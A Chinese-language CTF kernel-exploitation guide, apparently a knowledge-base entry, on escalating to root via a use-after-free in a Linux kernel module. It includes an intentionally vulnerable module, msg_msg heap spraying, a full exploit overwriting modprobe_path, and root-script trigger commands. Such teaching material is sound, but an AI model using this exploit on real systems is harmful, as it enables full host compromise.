---
title: Linux 内核模块 IOCTL 的 UAF 提权（kmalloc + msg_msg + modprobe_path）
categories: ["pwn"]
topics:
  - 有漏洞 LKM 的 kmalloc/kfree 与 unlocked_ioctl 路径
  - struct 字段偏移与 kmalloc 尺寸类对齐
  - msg_msg 头 0x30 布局与 kmalloc-64 占位重叠
  - 消息喷射提高 chunk 复用命中率
  - modprobe_path 覆写的触发条件与脚本提权
signals:
  - kernel pwn
  - lkm
  - ioctl
  - uaf
  - msg_msg
  - modprobe_path
  - qemu
load_when: 题目给了 .ko 与 ioctl 接口（或无源码的 /dev/xxx），dmesg 出现内核态 GPF 或 KASAN use-after-free，需要从 LKM 拿到 root shell 时
---

# Linux 内核模块 IOCTL 的 UAF 提权（kmalloc + msg_msg + modprobe_path）

> **适用版本** Linux 5.15–6.8 x86-64（SLUB、kmalloc-64）、kbuild + gcc 11–14、QEMU 8.2、glibc 2.35–2.39
> **最后更新** 2026-12-04
> **覆盖** vuln.ko 源码与 Makefile、ioctl 命令号与 struct 偏移、msg_msg 占位、modprobe_path exploit、QEMU 起环境与 Dockerfile
> **参考** kernel.org msg.h/kmod.c、man 2 ioctl、man 2 msgrcv、QEMU 文档

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**第一信号**：附件是 `vuln.ko` + `bzImage` + `run.sh`，连做两次 ioctl 后内核崩，或 dmesg 打 `BUG: KASAN: use-after-free in v_ioctl`——全局指针 `kfree` 后没置空、之后仍按原结构体访问，即 **UAF 读写原语**，几乎总配 `msg_msg` 占位提权。

```bash
uname -a; modinfo ./vuln.ko | head -8; ls -l /dev/vuln; cat /sys/module/vuln/sections/.text; grep -E ' modprobe_path$| prepare_kernel_cred$' /proc/kallsyms; cat /proc/sys/kernel/kptr_restrict /proc/sys/kernel/modprobe
objdump -d -M intel vuln.ko | grep -E 'cmp|copy_(from|to)_user|kmalloc|kfree'; grep -E 'CONFIG_(SLUB|INIT_ON_FREE|CHECKPOINT_RESTORE|STATIC_USERMODEHELPER)' /boot/config-$(uname -r)
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| ioctl 全返回 0，FREE 后再 ALLOC 崩在 `v_ioctl` | 全局指针悬垂（UAF） | 断点看 `g_obj`，确认 chunk 被谁复用 |
| dmesg 打 `slab-use-after-free`，size 段为 `kmalloc-64` | 直接给出目标 cache | `sizeof(struct)` 须落在 `(0x30,0x40]` 才能用 msg_msg 占位 |
| `/proc/kallsyms` 里 `modprobe_path` 有真地址 | 无需泄漏，`kptr_restrict=0` | 算 `slide = 实际 - 链接基址`，走 modprobe 链 |

## 核心知识点

### ioctl 路径、命令号编码与 file_operations 偏移

`ioctl(fd, req, arg)` 经 VFS 落到 `file->f_op->unlocked_ioctl(file, cmd, arg)`，无锁、无引用计数，这是 LKM 里 UAF 频发的根因。命令号按位域编码 `cmd = (_IOC_NONE << 30) | (size << 16) | (type << 8) | nr`，`_IO('v', 1) = ('v' << 8) | 1 = 0x7601`；本模块为便于阅读用裸值 `0x1337/0x1338/0x1339/0x133a`。`struct file_operations` 在 x86-64 6.6 上的前缀：`owner 0x00`、`llseek 0x08`、`read 0x10`、`write 0x18`、`read_iter 0x20`、`write_iter 0x28`、`iopoll 0x30`、`iterate_shared 0x38`、`poll 0x40`、`unlocked_ioctl 0x48`、`compat_ioctl 0x50`、`mmap 0x58`。**偏移随版本变动，必须 `pahole -C file_operations vmlinux` 或 `gdb -ex 'ptype /o struct file_operations'` 复核**，不要照抄。

### struct obj 布局与 kmalloc 尺寸类

| 字段 | 偏移 | 尺寸 | 说明 |
|---|---|---|---|
| `name` | `0x00` | `0x30` | `EDIT` 写这段（UAF 写 48 字节） |
| `buf` | `0x30` | `0x08` | 任意写的目标地址 |
| `len` | `0x38` | `0x08` | 写长度，`0 < len <= 0x1000` |

`kmalloc(0x40)` 落在 `kmalloc-64`：SLUB 尺寸类为 `8/16/32/64/96/128/192/256/512/1024/2048/4096`，`0x30`、`0x38`、`0x40` 全进 `kmalloc-64`（只有 `<=0x20` 才进 `kmalloc-32`）；`msg_msg` 最小分配恰好 `0x30 + msgsz`，尺寸对得上占位才成立。

### msg_msg 头 0x30 与占位重叠

`struct msg_msg { struct list_head m_list; long m_type; size_t m_ts; struct msg_msgseg *next; void *security; }` 在 x86-64 固定 `0x30` 字节：`m_list.next 0x00`、`m_list.prev 0x08`、`m_type 0x10`、`m_ts 0x18`、`next 0x20`、`security 0x28`。`msgsnd(qid, &m, msgsz, 0)` 分配 `0x30 + msgsz`，用户数据从 chunk 偏移 `0x30` 开始。

选 `msgsz = 0x10`：总分配 `0x40` → 命中 `kmalloc-64`，用户数据正好落在 `0x30..0x40`，**覆盖 `obj.buf` 与 `obj.len`**，悬垂对象即变成任意写原语。泄漏路线：`EDIT` 写 `name` 把 `m_ts` 改成 `0x1000`，`msgrcv(qid, buf, 0x1000, 0, MSG_COPY|IPC_NOWAIT)` 可越界读到 chunk+0x1030（`MSG_COPY` 不摘链，需 `CONFIG_CHECKPOINT_RESTORE=y`）。

### modprobe_path 覆写与 root 提权触发

`request_module()` 遇到未知二进制格式时调用 `call_usermodehelper`，路径取全局变量 `modprobe_path`（默认 `/sbin/modprobe`，见 `kernel/kmod.c`）；改成 `/tmp/x` 后执行一个头部畸形的文件，即可让**内核以 root 身份**跑 `/tmp/x`：

```bash
printf '#!/bin/sh\nchmod 777 /flag\ncat /flag > /tmp/out\n' > /tmp/x; chmod +x /tmp/x
echo -e '\xff\xff\xff\xff' > /tmp/t; chmod +x /tmp/t; /tmp/t; sleep 1; cat /tmp/out
```

地址来源 `/proc/kallsyms | grep ' modprobe_path$'`；KASLR 开着时 `slide = 实际 - 0xffffffff81000000`（vmlinux 链接基址）。示例 vmlinux 的 `modprobe_path = 0xffffffff82a3a7c0`（偏移 `0x1a3a7c0`），**换内核必须重取**。

### 喷射稳定性：freelist 复用与限流

`kfree` 后 chunk 落在 `kmalloc-64` freelist 头部，下一次同 cache 分配几乎必然返回它，顺序必须是 `ALLOC → FREE → 立即 msgsnd × N`，中间不能插任何 `0x40` 分配；`SLAB_FREELIST_RANDOM` 只打乱空闲链顺序，不影响这种立即复用。`init_on_free=1` 会清零 chunk，UAF 读变 0 但**写仍有效**，本链只依赖写。限值 `MSGMNI = 32000`、`MSGMNB = 16384`，`0x200 × 0x10 = 8KB` 远低于上限。

## 攻击链与解题流程

### Step 1：起环境并确认内核配置

**前提**：拿到 `bzImage` + `rootfs.cpio.gz`，本机装了 QEMU。

```bash
mkdir -p rootfs && (cd rootfs && cpio -idm < ../rootfs.cpio.gz); scripts/extract-ikconfig bzImage | grep -E 'CHECKPOINT_RESTORE|RANDOMIZE_BASE|STATIC_USERMODEHELPER'
```
**失败分支**：既无 `/boot/config` 也无源码树 → 用 `scripts/extract-ikconfig` 从 bzImage 抽；`CHECKPOINT_RESTORE` 未开则放弃 `MSG_COPY` 泄漏路线，改用 `pipe_buffer` 占位。

### Step 2：定位 ioctl 号与结构体布局

**前提**：有 `vuln.ko`（可无源码），已知设备节点。

```bash
objdump -d -M intel vuln.ko | grep -B2 -A2 '0x1337\|0x1338\|0x1339'; pahole -C msg_msg vmlinux | head -12
```
**失败分支**：grep 无命中 → 命令号可能是 `_IO('v',1)=0x7601`，按 `cmp eax, imm` 反查；模块被 strip 后无符号 → `rizin -A vuln.ko` 找 `fops` 表 `+0x48` 槽位的交叉引用。

### Step 3：确认 chunk 尺寸与 UAF 可复用

**前提**：CTF 的 `run.sh` 通常直接给 root shell，可在里面加 kprobe 观测。

```bash
printf '#include <fcntl.h>\n#include <sys/ioctl.h>\nint main(void){int f=open("/dev/vuln",0);ioctl(f,0x1337,0);ioctl(f,0x1338,0);ioctl(f,0x1337,0);return 0;}\n' > /tmp/t.c && gcc -static -o /tmp/t /tmp/t.c && echo 'r:km kmalloc' > /sys/kernel/debug/tracing/kprobe_events && echo 1 > /sys/kernel/debug/tracing/events/kprobes/km/enable && /tmp/t && tail -5 /sys/kernel/debug/tracing/trace
```
**失败分支**：两次 `kmalloc` 返回**同一地址**说明 UAF 成立且尺寸对得上；返回不同地址多为 `sizeof(struct) > 0x40` 或有别的分配插队 → 换 `kmalloc-96/128` 占位对象，`msgsz` 相应加大。

### Step 4：构造任意写（伪造 buf/len）

**前提**：已能从 kallsyms 读到 `modprobe_path`，`msgsz=0x10` 的占位能命中。

```bash
python3 -c "print(hex(0x40-0x30), hex(0x38-0x30), hex(0xffffffff82a3a7c0))"
```
**失败分支**：`WRITE` 返回 `-EFAULT` → `buf` 不是内核可写地址（用户地址会被 `access_ok` 拦）或 `len=0` 短路；`-EINVAL` → 命令号写错。

### Step 5：覆写 modprobe_path 并取 flag

**前提**：任意写就绪，目标内核**未**启用 `STATIC_USERMODEHELPER`。

```bash
cat /proc/sys/kernel/modprobe; /tmp/t; sleep 1; cat /tmp/out
```
**失败分支**：`/proc/sys/kernel/modprobe` 没变 → 写到了旧地址（`slide` 算错，重比 kallsyms）；变了但 `/tmp/out` 没出现 → `/tmp` 挂 `noexec`，改装 `/dev/shm/x` 并同步改 `modprobe_path`。

## 常见变体与绕过

- **msg_msgseg 二级链**：`msgsz > 4048` 时数据切到第二 chunk，`m_ts` 放大后可跨 chunk 任意读，适合把一次 OOB 扩成稳定泄漏。
- **换占位对象**：`pipe_buffer`（`kmalloc-1024`，含 `ops` 表指针）、`tty_struct`、`seq_operations`（`kmalloc-32`），SMEP/SMAP 下走 ROP。
- **提权目标**：`usermodehelper_path`（`STATIC_USERMODEHELPER` 时）或 `commit_creds(prepare_kernel_cred(0))`。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 | 本机实测 |
|---|---|---|---|
| gcc + make（kbuild） | gcc 12.3 / make 4.3 | `apt-get install -y gcc make linux-headers-$(uname -r)` | **否：需内核树，本机 MinGW gcc 14.2 出不了 .ko** |
| qemu-system-x86_64 | 8.2 | `apt-get install -y qemu-system-x86` | **否：本机无 QEMU** |
| pahole（dwarves） | 1.25 | `apt-get install -y dwarves` | **否：需带 DWARF 的 vmlinux** |
| python3 | 3.12.6 | `apt-get install -y python3` | 是（仅跑下面的布局校验脚本） |

### 最小可复现示例

`lkm_demo.py`——用 `ctypes` 复算 `struct obj` 与 `msg_msg` 的字段偏移、尺寸类、重叠关系与地址换算（本机无内核/QEMU，用它替代实跑；结构定义与 C 源码逐字段一致）：

```python
#!/usr/bin/env python3
# Pure stdlib: struct layout, kmalloc bucket, msg_msg offsets, privesc address math.
import ctypes

class Obj(ctypes.Structure):                      # must match struct obj in vuln.c
    _fields_ = [("name", ctypes.c_char * 0x30), ("buf", ctypes.c_void_p), ("len", ctypes.c_size_t)]
class MsgMsg(ctypes.Structure):                   # include/linux/msg.h, x86-64
    _fields_ = [("m_list_next", ctypes.c_void_p), ("m_list_prev", ctypes.c_void_p),
                ("m_type", ctypes.c_long), ("m_ts", ctypes.c_size_t),
                ("next", ctypes.c_void_p), ("security", ctypes.c_void_p)]

CACHES = (8, 16, 32, 64, 96, 128, 192, 256, 512, 1024, 2048, 4096)
SZ = ctypes.sizeof(Obj); HDR = ctypes.sizeof(MsgMsg); BUCKET = min(c for c in CACHES if c >= SZ)
OFF = [("m_list.next", MsgMsg.m_list_next.offset), ("m_list.prev", MsgMsg.m_list_prev.offset),
       ("m_type", MsgMsg.m_type.offset), ("m_ts", MsgMsg.m_ts.offset),
       ("next", MsgMsg.next.offset), ("security", MsgMsg.security.offset)]
target = 0xFFFFFFFF82A3A7C0                      # /proc/kallsyms | grep ' modprobe_path$'
print("obj       name@0x%02x buf@0x%02x len@0x%02x sizeof=0x%02x -> kmalloc-%d" % (Obj.name.offset, Obj.buf.offset, Obj.len.offset, SZ, BUCKET))
print("msg_msg   %s" % " ".join("%s@0x%02x" % (n, o) for n, o in OFF))
print("msg_msg   sizeof=0x%02x (fixed header), alloc = 0x30 + msgsz" % HDR)
print("overlap   msgsz=0x%02x -> alloc 0x%02x, user data at [0x%02x,0x%02x)" % (BUCKET - HDR, BUCKET, HDR, BUCKET))
print("overlap   data[0x00] == obj.buf, data[0x%02x] == obj.len -> forged buf/len = arbitrary write" % (Obj.len.offset - HDR))
print("EDIT      span [0x00,0x%02x) covers: %s" % (Obj.buf.offset, ",".join(n for n, o in OFF if o < Obj.buf.offset)))
print("OOB read  m_ts=0x%04x, data@0x%02x -> reachable chunk+0x%04x = %d kmalloc-%d chunks" % (0x1000, HDR, HDR + 0x1000, 0x1000 // BUCKET + 1, BUCKET))
print("vmlinux   base=%#018x modprobe_path=%#x off=%#x slide=%#x" % (0xFFFFFFFF81000000, target, target - 0xFFFFFFFF81000000, 0x0))
print("fake data = %s -> buf=%#x len=8" % ((target.to_bytes(8, "little") + (8).to_bytes(8, "little")).hex(), target))
print("payload   = %s -> /sbin/modprobe becomes /tmp/x\nchunk     addr=%#x owner=msg_msg data@%#x" % (b"/tmp/x\x00\x00".hex(), 0xFFFF888003A4B000, 0xFFFF888003A4B000 + HDR))
# 期望输出:（python3 lkm_demo.py，Python 3.12.6 实跑）
# obj       name@0x00 buf@0x30 len@0x38 sizeof=0x40 -> kmalloc-64
# msg_msg   m_list.next@0x00 m_list.prev@0x08 m_type@0x10 m_ts@0x18 next@0x20 security@0x28
# msg_msg   sizeof=0x30 (fixed header), alloc = 0x30 + msgsz
# overlap   msgsz=0x10 -> alloc 0x40, user data at [0x30,0x40)
# overlap   data[0x00] == obj.buf, data[0x08] == obj.len -> forged buf/len = arbitrary write
# EDIT      span [0x00,0x30) covers: m_list.next,m_list.prev,m_type,m_ts,next,security
# OOB read  m_ts=0x1000, data@0x30 -> reachable chunk+0x1030 = 65 kmalloc-64 chunks
# vmlinux   base=0xffffffff81000000 modprobe_path=0xffffffff82a3a7c0 off=0x1a3a7c0 slide=0x0
# fake data = c0a7a382ffffffff0800000000000000 -> buf=0xffffffff82a3a7c0 len=8
# payload   = 2f746d702f780000 -> /sbin/modprobe becomes /tmp/x
# chunk     addr=0xffff888003a4b000 owner=msg_msg data@0xffff888003a4b030
```

### 有漏洞的 LKM（vuln.c + Makefile）

```c
#include <linux/module.h>
#include <linux/fs.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#define DEVNAME "vuln"
struct obj { char name[0x30]; char *buf; size_t len; };   /* sizeof 0x40 -> kmalloc-64 */
static struct obj *g_obj;
static long v_ioctl(struct file *f, unsigned int cmd, unsigned long arg)
{
    if (cmd == 0x1337) {                                  /* ALLOC */
        g_obj = kmalloc(sizeof(*g_obj), GFP_KERNEL);
        if (!g_obj) return -ENOMEM;
        memset(g_obj->name, 'A', sizeof(g_obj->name));
        g_obj->buf = NULL; g_obj->len = 0;
    } else if (cmd == 0x1338) {                           /* FREE: 不置空 g_obj -> UAF */
        kfree(g_obj);
    } else if (cmd == 0x1339) {                           /* EDIT: 踩 chunk 0x00..0x30 */
        if (copy_from_user(g_obj->name, (void __user *)arg, sizeof(g_obj->name))) return -EFAULT;
    } else if (cmd == 0x133a) {                           /* WRITE: g_obj->buf/len 任意写 */
        if (!g_obj->len || g_obj->len > 0x1000) return -EINVAL;
        if (copy_from_user(g_obj->buf, (void __user *)arg, g_obj->len)) return -EFAULT;
    }
    return (cmd >= 0x1337 && cmd <= 0x133a) ? 0 : -EINVAL;
}

static const struct file_operations v_ops = { .owner = THIS_MODULE, .unlocked_ioctl = v_ioctl };
static int __init v_init(void) { return register_chrdev(0x26a, DEVNAME, &v_ops) < 0 ? -1 : 0; }
static void __exit v_exit(void) { unregister_chrdev(0x26a, DEVNAME); }
module_init(v_init); module_exit(v_exit);
MODULE_LICENSE("GPL");
```

```make
obj-m += vuln.o
KDIR ?= /lib/modules/$(shell uname -r)/build
all:
	$(MAKE) -C $(KDIR) M=$(PWD) modules
```

### QEMU 起环境

```bash
make -C /lib/modules/$(uname -r)/build M=$PWD modules; gcc -static -O2 -o exploit exploit.c; cp exploit vuln.ko rootfs/
(cd rootfs && find . -print0 | cpio --null -ov --format=newc | gzip -9 > ../rootfs.cpio.gz)
qemu-system-x86_64 -m 256M -smp 1 -kernel bzImage -initrd rootfs.cpio.gz -append "console=ttyS0 kaslr quiet" -nographic -s
# 起机后：insmod vuln.ko && mknod /dev/vuln c 618 0 && chmod 666 /dev/vuln && su ctf -c /exploit
# 对照 nokaslr：-append "console=ttyS0 nokaslr quiet"；gdb：gdb vmlinux -ex 'target remote :1234'
```

### 用户态 exploit（FD 喷射 + msg_msg 占位 + modprobe_path 覆写）

```c
#define _GNU_SOURCE
#include <fcntl.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/msg.h>
#define NQ 0x200
struct msg { long mtype; char data[0x10]; };   /* 0x30 + 0x10 = 0x40 -> kmalloc-64 */
int main(void)
{
    unsigned long modprobe = 0xffffffff82a3a7c0UL;   /* /proc/kallsyms: grep ' modprobe_path$' */
    int fds[0x40], qids[NQ], i; struct msg m = {1, {0}};
    for (i = 0; i < 0x40; i++) fds[i] = open("/dev/vuln", O_RDONLY);   /* FD 喷射 */
    for (i = 0; i < NQ; i++) qids[i] = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    *(unsigned long *)&m.data[0] = modprobe, *(unsigned long *)&m.data[8] = 8;   /* obj.buf / obj.len */
    ioctl(fds[0], 0x1337, 0);                         /* kmalloc(0x40) */
    ioctl(fds[0], 0x1338, 0);                         /* kfree，g_obj 悬垂 */
    for (i = 0; i < NQ; i++) msgsnd(qids[i], &m, sizeof(m.data), 0);   /* 占位：冻结 buf/len */
    ioctl(fds[0], 0x133a, "/tmp/x");                  /* copy_from_user(modprobe_path, "/tmp/x", 8) */
    system("printf '#!/bin/sh\\nchmod 777 /flag\\ncat /flag > /tmp/out\\n' > /tmp/x; chmod +x /tmp/x");
    system("echo -e '\\xff\\xff\\xff\\xff' > /tmp/t; chmod +x /tmp/t; /tmp/t");
    return 0;
}
```

### Dockerfile（只装 build 依赖与 QEMU；模块必须用目标内核头文件编译）

```dockerfile
FROM ubuntu:22.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y --no-install-recommends \
      gcc make bison flex bc libelf-dev libssl-dev cpio gzip xz-utils pahole qemu-system-x86 \
      && rm -rf /var/lib/apt/lists/*
WORKDIR /w
COPY vuln.c Makefile exploit.c ./
# KVER 必须等于 bzImage 版本（头文件放 /usr/src/linux-headers-$KVER）：RUN make KDIR=/usr/src/linux-headers-$KVER
```

## 易错点与验证

| 现象 | 原因 | 验证方式 |
|---|---|---|
| `WRITE` 返回 `-EFAULT` | `buf` 是用户地址或不可写内核地址 | dmesg 无输出说明被 `access_ok` 拦，重核 kallsyms 地址 |
| 覆写后 `/proc/sys/kernel/modprobe` 不变 | `slide` 算错（KASLR 偏移） | 用 kallsyms 实时值与写入地址比对 |
| 路径变了但脚本没执行 | `/tmp` 为 `noexec`，或 `STATIC_USERMODEHELPER=y` | `mount` 看挂载选项；`cat /proc/sys/kernel/modprobe` 是否为空 |

## 进阶方向

1. **稳定泄漏 + 控制流劫持**：相邻 chunk 放 `msg_msg` 拿堆基址、放 `pipe_buffer` 拿内核基址（`ops` 在 `.data`）；SMEP/SMAP 下放弃写 `.data`，改 `seq_operations` 占位配 `commit_creds(prepare_kernel_cred(0))` ROP。
3. **cross-cache 与加固绕过**：`init_on_free=1` 与 `SLAB_FREELIST_HARDENED` 挡不住页级复用——先耗尽 `kmalloc-64` 再整页释放给 `kmalloc-1024`。

## 参考来源

- [include/linux/msg.h — struct msg_msg 定义](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/include/linux/msg.h) —— 访问于 2026-12-04
- [kernel/kmod.c — call_modprobe / modprobe_path](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/kernel/kmod.c) —— 访问于 2026-12-04
- [include/linux/fs.h — struct file_operations](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/include/linux/fs.h) —— 访问于 2026-12-04
- [man 2 ioctl](https://man7.org/linux/man-pages/man2/ioctl.2.html) —— 访问于 2026-12-04
- [man 2 msgrcv（MSG_COPY 语义）](https://man7.org/linux/man-pages/man2/msgrcv.2.html) —— 访问于 2026-12-04
- [Kernel Memory Allocation Guide](https://docs.kernel.org/core-api/memory-allocation.html) —— 访问于 2026-12-04
- [QEMU System Invocation（-kernel/-initrd/-append）](https://www.qemu.org/docs/master/system/invocation.html) —— 访问于 2026-12-04
